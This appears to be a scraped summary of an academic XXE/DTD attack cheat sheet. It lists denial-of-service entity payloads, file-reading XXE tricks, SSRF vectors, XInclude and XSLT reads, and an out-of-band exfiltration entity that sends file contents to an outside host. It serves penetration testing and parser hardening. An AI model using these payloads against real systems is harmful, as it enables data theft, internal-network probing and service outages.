# web-in-security (RUB / Chair for Network and Data Security) - DTD Cheat Sheet
Source: https://web-in-security.blogspot.com/2016/03/xxe-cheat-sheet.html
Authors: Christopher Spaeth, Christian Mainka (@CheariX), Vladislav Mladenov | Scraped 2026-11-29 | The authoritative academic DTD-attack taxonomy. Companion: their SAML XXE post + XML parser evaluation.

## 1. Denial-of-Service
- Entity-support test: small nested a0/a1/a2 - if parsing slows, parser likely insecure.
- Billion Laughs (Klein 2002): a0..a4 each 10x prior -> ~11111 refs from ~30KB.
- Billion Laughs via PARAMETER entities (Spaeth 2015): external DTD defines %a0..%a4, general entity g="%a4;" - bypasses internal-subset restrictions.
- Quadratic Blowup: one huge entity referenced many times.
- Recursive general entities (not well-formed per WFC: No Recursion) - some parsers still choke.
- External general entities (Steuck 2002): entity -> large/blocking file (C:/pagefile.sys, /dev/random) - needs a large XML doc to amplify.
- Parameter Laughs (Pipping 2021, CVE-2021-3541 libxml2): parameter entities + DELAYED interpretation to sneak parameter entities into the internal subset where undisguised ones are disallowed.

## 2. Classic XXE (direct feedback channel)
- Steuck 2002: `<!ENTITY file SYSTEM "file:///sys/power/image_size">` then `<data>&file;</data>`. Note: forbidden XML chars (`<`, `&`) in the target file (e.g. /etc/fstab) raise a parser exception and ABORT - use php://filter base64 or CDATA wrapping to read such files. /sys/power/image_size is a safe one-line test file.
- netdoc: scheme (Java): `netdoc:/sys/power/image_size` (@Nirgoldshlager).
- UTF-16 / UTF-7 charset change to bypass ASCII blacklists (Dawid Golunski, eBay/Magento advisory): `iconv -f UTF-8 -t UTF-16`.

## 3. Evolved XXE - direct feedback (bypass restrictions)
- CDATA-wrap trick (Morgan 2014): external DTD defines `%start="<![CDATA["`, `%goodies SYSTEM "file:///..."`, `%end="]]>"`, `%all='%start;%goodies;%end;'` -> read files containing `<`/`&` by wrapping them in CDATA. Reference `&all;` in body.
- Spaeth 2015 variant: DOCTYPE SYSTEM points at external DTD, body uses `&all;`.
- Abusing attribute values (Yunusov 2013): bypass [WFC: No External Entity References] by building `<!ENTITY internal '%payload;'>` via external param entity, referenced in `<data attrib='&internal;'/>`.
- Error-based via parameter entities (Sharoglazov 2018): ext.dtd with %file/%eval/%error -> file content in FileNotFound error.
- Local-DTD reuse (Sharoglazov 2018): e.g. `file:///opt/IBM/WebSphere/AppServer/properties/sip-app_1_0.dtd` redefine `%condition`; works where external subsets are blocked (internal subset only). mohemiv provides a local-DTD list.

## 4. Evolved XXE - Out-of-Band channels
- OOB (Yunusov 2013): DOCTYPE SYSTEM -> parameterEntity_oob.dtd: `%file` + `%all "<!ENTITY send SYSTEM 'http://pub/?%file;'>" %all;`, body `<data>&send;</data>`.
- OOB param-entities-only variant: body plain, `%remote; %send;` in DTD.
- OOB via FTP (Novikov 2014): `ftp://` reads files of ARBITRARY length (HTTP URL limits bypassed) - needs a modified FTP server.
- SchemaEntity attack (Spaeth 2015): exfil via xsi:schemaLocation / xsi:noNamespaceSchemaLocation / XInclude href built from `&internal;`.

## 5. SSRF vectors
- DOCTYPE SYSTEM "http://internal/"; external general entity `<!ENTITY remote SYSTEM "http://internalSystem/file.xml">`; external parameter entity; XInclude `<xi:include href="http://...">`; schemaLocation / noNamespaceSchemaLocation pointing at attacker XSD. Some parsers invoke a URL even without a well-formed target.

## 6. JSON webservice trick (Antti Rantasaari/NetSPI)
Switch Content-Type application/json -> application/xml; convert params to XML elements under a single `<root>`; add DOCTYPE + entity.

## 7. XInclude (Morgan 2014)
`<data xmlns:xi="http://www.w3.org/2001/XInclude"><xi:include href="/sys/power/image_size"/></data>` - no DOCTYPE needed.

## 8. XSLT attack
`<xsl:value-of select="document('/sys/power/image_size')"/>` - XSLT document() reads files independently of entities.
